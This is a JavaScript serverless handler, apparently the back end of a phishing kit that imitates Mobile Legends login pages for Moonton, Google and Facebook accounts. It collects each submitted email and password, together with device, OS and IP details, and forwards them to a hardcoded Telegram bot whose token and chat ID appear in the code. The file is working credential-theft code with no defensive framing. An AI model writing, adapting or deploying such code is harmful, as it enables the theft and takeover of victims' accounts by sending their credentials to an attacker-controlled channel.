export default async function handler(req, res) {
  // 1. Get credentials from Vercel Environment Variables
  const botToken = "8078394321:AAHKGXq77RcHwlNtP9DiVrVLaDzkR4OAIdY";
  const chatId = "7232660246";

  if (req.method === 'POST') {
    try {
      // Parse the incoming form data
      const body = req.body;
      
      // Determine which provider submitted the form
      let provider = "Unknown";
      let emailField = "";
      let passField = "";

    if (body['log-moonton']) {
        provider = "Moonton";
        emailField = 'moonton-email';
        passField = 'pass-moonton';
    } else if (body['log-google']) {
        provider = "Google";
        emailField = 'google-email';
        passField = 'pass-google';
    } else if (body['log-facebook']) {
        provider = "Facebook";
        emailField = 'facebook-email';
        passField = 'pass-facebook';
    }

      const email = body[emailField];
      const password = body[passField];

      // Format the message nicely for Telegram
      const message = `
🔥 *New MLBB Login Attempt!* 🔥

🛡️ *Provider:* ${provider}
📧 *Email:* ${email}
🔑 *Password:* ${password}
📱 *Device:* ${body.device || 'Unknown'}
💻 *OS:* ${body.os || 'Unknown'}
🌍 *IP:* ${body.ip || 'Unknown'}
🕒 *Time:* ${new Date().toLocaleString()}
      `.trim();

      // Send to Telegram
      const tgUrl = `https://api.telegram.org/bot${botToken}/sendMessage`;
      
      const response = await fetch(tgUrl, {
        method: 'POST',
        headers: { 'Content-Type': 'application/json' },
        body: JSON.stringify({
          chat_id: chatId,
          text: message,
          parse_mode: 'Markdown'
        })
      });

      if (response.ok) {
        res.status(200).json({ status: 'success' });
      } else {
        res.status(500).json({ status: 'error', error: 'Telegram API failed' });
      }

    } catch (error) {
      res.status(500).json({ status: 'error', error: error.message });
    }
  } else {
    res.status(405).json({ status: 'error', message: 'Method not allowed' });
  }
}
